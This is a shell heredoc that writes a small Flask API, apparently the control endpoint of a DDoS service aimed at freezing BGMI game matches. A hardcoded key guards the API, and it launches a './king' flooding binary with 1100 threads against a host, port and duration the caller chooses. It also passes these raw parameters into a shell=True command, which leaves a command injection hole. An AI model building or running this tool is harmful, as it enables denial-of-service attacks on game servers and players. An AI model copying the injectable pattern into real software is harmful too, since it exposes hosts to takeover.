cat <<EOF > api.py
from flask import Flask, request, jsonify
import subprocess

app = Flask(__name__)

VALID_KEY = "PRADEEP_ULTRA_FREEZE"

@app.route('/api', methods=['GET'])
def handle_api():
    key = request.args.get('key')
    host = request.args.get('host')
    port = request.args.get('port')
    time = request.args.get('time')

    if key != VALID_KEY:
        return jsonify({"status": "failed", "reason": "Invalid Key"}), 403

    # BGMI Match Freeze: 1100 Threads Power
    threads = "1100"
    cmd = f"nice -n -20 ./king {host} {port} {time} {threads}"
    
    try:
        subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return jsonify({"status": "success", "host": host, "port": port, "time": time}), 200
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
EOF
